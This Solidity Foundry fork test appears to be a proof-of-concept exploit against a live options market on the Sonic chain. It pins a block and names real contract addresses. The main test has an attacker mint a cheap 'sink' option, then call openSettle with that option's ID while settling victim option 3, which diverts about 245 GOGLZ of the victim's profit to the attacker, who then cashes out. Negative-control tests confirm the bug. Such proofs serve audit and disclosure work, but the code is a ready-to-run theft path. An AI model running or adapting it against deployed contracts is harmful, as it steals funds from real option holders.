// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.26;

import {Test} from "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IWETH {
    function deposit() external payable;
    function withdraw(uint256) external;
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IPositionManager {
    function mintPosition(address handler, bytes calldata data) external returns (uint256);
    function burnPosition(address handler, bytes calldata data) external returns (uint256);
}

interface IOptionMarket {
    struct OptionTicks {
        address _handler;
        address pool;
        address hook;
        int24 tickLower;
        int24 tickUpper;
        uint256 liquidityToUse;
    }
    struct OptionParams {
        OptionTicks[] optionTicks;
        uint256 ttl;
        uint256 maxCostAllowance;
        int24 tickLower;
        int24 tickUpper;
        bool isCall;
    }
    struct SettleOptionParams {
        uint256 optionId;
        address[] swapper;
        bytes[] swapData;
        uint256[] liquidityToSettle;
    }
    struct AssetsCache {
        uint256 totalProfit;
        uint256 totalAssetRelocked;
        address assetToUse;
        address assetToGet;
        bool isSettle;
    }
    function mintOption(OptionParams calldata) external;
    function ownerOf(uint256) external view returns (address);
    function optionIds() external view returns (uint256);
    function opData(uint256) external view returns (uint256,uint256,int24,int24,bool);
}

interface IOpenSettlement {
    struct SettleOptionParams {
        uint256 optionId;
        address[] swapper;
        bytes[] swapData;
        uint256[] liquidityToSettle;
    }
    function openSettle(address market, uint256 optionId, SettleOptionParams calldata p)
        external
        returns (IOptionMarket.AssetsCache memory);
}

interface ISwapRouter {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        int24 tickSpacing;
        address recipient;
        uint256 deadline;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }
    function exactInputSingle(ExactInputSingleParams calldata params) external payable returns (uint256 amountOut);
}

contract EX57ForkTest is Test {
    address constant HANDLER = 0x6a5660a471AE692f4342e167F38697528159fbf5;
    address constant POOL = 0x1f4eFC47e5A5Ab6539d95A76e2dDE6d74462acEa;
    address constant HOOK_1W = 0xDb0Da9A929aC30E123695EEa8E44B1e167213dCb;
    address constant MARKET = 0x76D6253c915721F62DDaDB2491cD10dB1DACD652;
    address constant POSITION_MANAGER = 0xC87520C85c56Eb83122ABA145912A5F7a7f927c5;
    address constant OPEN_SETTLEMENT = 0x7Da345f6c8746d1E3818410846f480De4f17A722;
    address constant SWAPPER_SHADOW = 0x9AC5B1D73011a75C8D34155F69560A7a2a7D33e0;
    address constant SHADOW_ROUTER = 0x5543c6176FEb9B4b179078205d7C29EEa2e2d695;
    address constant GOGLZ = 0x9fDbC3f8Abc05Fa8f3Ad3C17D2F806c1230c4564;
    address constant WS = 0x039e2fB66102314Ce7b64Ce5Ce3E5183bc94aD38;

    uint256 constant OPTION3_LIQ = 20242720515177556895393;
    uint256 constant PIN = 84437256;

    struct MintPositionParams {
        address pool;
        address hook;
        int24 tickLower;
        int24 tickUpper;
        uint128 liquidity;
    }

    uint256 forkBlock;

    function setUp() public {
        vm.createSelectFork(vm.envOr("FORK_RPC", string("https://sonic-rpc.publicnode.com")), PIN);
        forkBlock = block.number;
    }

    function _swap(address tokenIn, address tokenOut, uint256 amountIn, address recipient) internal returns (uint256 out) {
        IERC20(tokenIn).approve(SHADOW_ROUTER, type(uint256).max);
        out = ISwapRouter(SHADOW_ROUTER).exactInputSingle(
            ISwapRouter.ExactInputSingleParams({
                tokenIn: tokenIn,
                tokenOut: tokenOut,
                tickSpacing: 100,
                recipient: recipient,
                deadline: block.timestamp,
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
    }

    // Positive control: realistic cycle starting with native S only (no GOGLZ deal).
    // Swap S->wS->GOGLZ to fund LP+option mint, steal option 3 profit, sell GOGLZ->wS->S.
    function test_realistic_full_cycle_and_exit() public {
        address attacker = address(0xA11CE);
        vm.deal(attacker, 1 ether); // 1 native S for gas + working capital
        vm.coinbase(address(0)); // avoid coinbase transfer issues

        // Logs for pinned block state
        emit log_named_uint("pinned_block", forkBlock);
        emit log_named_uint("optionIds_before", IOptionMarket(MARKET).optionIds());
        emit log_named_address("victim_owner", IOptionMarket(MARKET).ownerOf(3));
        (uint256 aLen, uint256 expiry, int24 tl, int24 tu, bool isCall) = IOptionMarket(MARKET).opData(3);
        emit log_named_uint("opt3_tickArrayLen", aLen);
        emit log_named_uint("opt3_expiry", expiry);
        emit log_named_int("opt3_tickLower", tl);
        emit log_named_int("opt3_tickUpper", tu);
        emit log_named_string("opt3_isCall", isCall ? "true" : "false");

        bytes32 key = keccak256(abi.encodePacked(HANDLER, MARKET));
        // Note: exact PositionManager mapping key is not required for the test.

        uint256 startS = attacker.balance;
        vm.startPrank(attacker);

        // 1) Wrap 0.01 S -> wS and buy GOGLZ for LP + option mint.
        IWETH(WS).deposit{value: 0.001 ether}();
        uint256 wsForBuy = IERC20(WS).balanceOf(attacker);
        uint256 goglzBought = _swap(WS, GOGLZ, wsForBuy, attacker);
        emit log_named_uint("goglz_bought_for_capital", goglzBought);

        IERC20(GOGLZ).approve(POSITION_MANAGER, type(uint256).max);
        IERC20(GOGLZ).approve(MARKET, type(uint256).max);

        // 2) Mint LP liquidity in the option-3 range (cost ~0.00759 GOGLZ).
        uint256 g0 = IERC20(GOGLZ).balanceOf(attacker);
        bytes memory mintData = abi.encode(
            MintPositionParams({pool: POOL, hook: HOOK_1W, tickLower: 8300, tickUpper: 8400, liquidity: 1e18}),
            bytes("")
        );
        IPositionManager(POSITION_MANAGER).mintPosition(HANDLER, mintData);
        uint256 lpMintCost = g0 - IERC20(GOGLZ).balanceOf(attacker);
        emit log_named_uint("lp_mint_cost_goglz_wei", lpMintCost);

        // 3) Mint cheap sink option 4 (call, 1 day TTL), owned by attacker.
        g0 = IERC20(GOGLZ).balanceOf(attacker);
        IOptionMarket.OptionTicks[] memory ticks = new IOptionMarket.OptionTicks[](1);
        ticks[0] = IOptionMarket.OptionTicks({
            _handler: HANDLER,
            pool: POOL,
            hook: HOOK_1W,
            tickLower: 8300,
            tickUpper: 8400,
            liquidityToUse: 1e17
        });
        IOptionMarket(MARKET).mintOption(
            IOptionMarket.OptionParams({
                optionTicks: ticks,
                ttl: 86400,
                maxCostAllowance: type(uint256).max,
                tickLower: 8300,
                tickUpper: 8400,
                isCall: true
            })
        );
        uint256 sinkId = IOptionMarket(MARKET).optionIds();
        uint256 optionMintCost = g0 - IERC20(GOGLZ).balanceOf(attacker);
        emit log_named_uint("sink_option_id", sinkId);
        emit log_named_address("sink_owner", IOptionMarket(MARKET).ownerOf(sinkId));
        emit log_named_uint("option_mint_cost_goglz_wei", optionMintCost);
        require(sinkId == 4 && IOptionMarket(MARKET).ownerOf(sinkId) == attacker, "sink ownership");

        // 4) Settle victim option 3, profit redirected to ownerOf(4)=attacker.
        address[] memory swappers = new address[](1);
        swappers[0] = SWAPPER_SHADOW;
        bytes[] memory swapDatas = new bytes[](1);
        swapDatas[0] = abi.encode(int24(100), uint256(0));
        uint256[] memory liqs = new uint256[](1);
        liqs[0] = OPTION3_LIQ;
        address victim = IOptionMarket(MARKET).ownerOf(3);
        uint256 victimBefore = IERC20(GOGLZ).balanceOf(victim);
        g0 = IERC20(GOGLZ).balanceOf(attacker);
        IOptionMarket.AssetsCache memory ac = IOpenSettlement(OPEN_SETTLEMENT).openSettle(
            MARKET,
            sinkId,
            IOpenSettlement.SettleOptionParams({
                optionId: 3,
                swapper: swappers,
                swapData: swapDatas,
                liquidityToSettle: liqs
            })
        );
        uint256 profitReceived = IERC20(GOGLZ).balanceOf(attacker) - g0;
        uint256 victimDelta = IERC20(GOGLZ).balanceOf(victim) - victimBefore;
        emit log_named_uint("settle_totalProfit", ac.totalProfit);
        emit log_named_uint("settle_totalAssetRelocked", ac.totalAssetRelocked);
        emit log_named_uint("attacker_profit_received_goglz_wei", profitReceived);
        emit log_named_uint("victim_delta_goglz_wei", victimDelta);
        require(profitReceived > 245e18, "profit too low");
        require(victimDelta == 0, "victim paid");

        // 5) Sell all GOGLZ -> wS on Shadow v3, unwrap wS -> native S.
        uint256 goglzAll = IERC20(GOGLZ).balanceOf(attacker);
        uint256 wsReceived = _swap(GOGLZ, WS, goglzAll, attacker);
        emit log_named_uint("goglz_sold_wei", goglzAll);
        emit log_named_uint("ws_received_from_exit_wei", wsReceived);
        uint256 wsAll = IERC20(WS).balanceOf(attacker);
        IWETH(WS).withdraw(wsAll);
        vm.stopPrank();

        uint256 endS = attacker.balance;
        emit log_named_uint("attacker_start_s_wei", startS);
        emit log_named_uint("attacker_end_s_wei", endS);
        emit log_named_uint("attacker_gross_s_delta_wei", endS - startS);
        emit log_named_uint("attacker_goglz_balance_after", IERC20(GOGLZ).balanceOf(attacker));
        emit log_named_uint("dossier_exact_profit_goglz_wei", 245706481782616840725);
    }

    // Independent negative control A: correct optionId=3 pays victim, attacker gets 0.
    function test_negative_control_correct_id_pays_victim() public {
        address attacker = address(0xA11CE);
        vm.deal(attacker, 1 ether);
        address[] memory swappers = new address[](1);
        swappers[0] = SWAPPER_SHADOW;
        bytes[] memory swapDatas = new bytes[](1);
        swapDatas[0] = abi.encode(int24(100), uint256(0));
        uint256[] memory liqs = new uint256[](1);
        liqs[0] = OPTION3_LIQ;
        address victim = IOptionMarket(MARKET).ownerOf(3);
        uint256 victimBefore = IERC20(GOGLZ).balanceOf(victim);
        uint256 attackerBefore = IERC20(GOGLZ).balanceOf(attacker);
        vm.prank(attacker);
        IOpenSettlement(OPEN_SETTLEMENT).openSettle(
            MARKET,
            3,
            IOpenSettlement.SettleOptionParams({
                optionId: 3,
                swapper: swappers,
                swapData: swapDatas,
                liquidityToSettle: liqs
            })
        );
        emit log_named_uint("control_victim_delta", IERC20(GOGLZ).balanceOf(victim) - victimBefore);
        emit log_named_uint("control_attacker_delta", IERC20(GOGLZ).balanceOf(attacker) - attackerBefore);
        assertEq(IERC20(GOGLZ).balanceOf(victim) - victimBefore, 245706481782616840725);
        assertEq(IERC20(GOGLZ).balanceOf(attacker) - attackerBefore, 0);
    }

    // Independent negative control B: openSettle with non-existent optionId reverts.
    function test_negative_control_nonexistent_sink_reverts() public {
        address attacker = address(0xA11CE);
        vm.deal(attacker, 1 ether);
        address[] memory swappers = new address[](1);
        swappers[0] = SWAPPER_SHADOW;
        bytes[] memory swapDatas = new bytes[](1);
        swapDatas[0] = abi.encode(int24(100), uint256(0));
        uint256[] memory liqs = new uint256[](1);
        liqs[0] = OPTION3_LIQ;
        vm.prank(attacker);
        vm.expectRevert();
        IOpenSettlement(OPEN_SETTLEMENT).openSettle(
            MARKET,
            999,
            IOpenSettlement.SettleOptionParams({
                optionId: 3,
                swapper: swappers,
                swapData: swapDatas,
                liquidityToSettle: liqs
            })
        );
        emit log_string("nonexistent sink optionId 999 reverted as expected");
    }

    // Independent negative control C: settling an unexpired/new option with profit=0 returns 0.
    // Also proves option 1/2 (expired calls) have zero profit and cannot be drained.
    function test_negative_control_options_1_2_zero_profit() public {
        address attacker = address(0xA11CE);
        vm.deal(attacker, 1 ether);
        address[] memory swappers = new address[](1);
        swappers[0] = SWAPPER_SHADOW;
        bytes[] memory swapDatas = new bytes[](1);
        swapDatas[0] = abi.encode(int24(100), uint256(0));
        uint256[] memory liqs1 = new uint256[](1);
        liqs1[0] = 3957199725850273297705;
        uint256[] memory liqs2 = new uint256[](1);
        liqs2[0] = 134408839575545527;
        uint256 beforeBal = IERC20(GOGLZ).balanceOf(attacker);
        vm.startPrank(attacker);
        IOptionMarket.AssetsCache memory ac1 = IOpenSettlement(OPEN_SETTLEMENT).openSettle(
            MARKET, 1, IOpenSettlement.SettleOptionParams({optionId: 1, swapper: swappers, swapData: swapDatas, liquidityToSettle: liqs1})
        );
        IOptionMarket.AssetsCache memory ac2 = IOpenSettlement(OPEN_SETTLEMENT).openSettle(
            MARKET, 2, IOpenSettlement.SettleOptionParams({optionId: 2, swapper: swappers, swapData: swapDatas, liquidityToSettle: liqs2})
        );
        vm.stopPrank();
        emit log_named_uint("opt1_profit", ac1.totalProfit);
        emit log_named_uint("opt2_profit", ac2.totalProfit);
        emit log_named_uint("attacker_goglz_gain", IERC20(GOGLZ).balanceOf(attacker) - beforeBal);
        assertEq(ac1.totalProfit, 0);
        assertEq(ac2.totalProfit, 0);
        assertEq(IERC20(GOGLZ).balanceOf(attacker) - beforeBal, 0);
    }
}
